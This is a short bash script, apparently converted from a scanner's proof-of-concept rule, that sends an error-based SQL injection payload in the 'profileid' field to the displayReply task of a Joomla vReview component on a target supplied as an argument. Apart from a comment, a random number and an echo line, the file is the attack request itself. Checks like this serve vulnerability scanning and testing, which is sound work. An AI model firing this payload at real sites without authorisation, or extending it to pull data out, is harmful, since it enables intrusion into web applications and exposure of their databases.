#!/bin/bash
# Converted from pocs\joomla-component-vreview-sql.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/index.php?option=com_vreview&task=displayReply" "Content-Type:application/x-www-form-urlencoded" "profileid=-8511 OR 1 GROUP BY CONCAT(0x7e,md5($r1),0x7e,FLOOR(RAND(0)*2)) HAVING MIN(0)#"
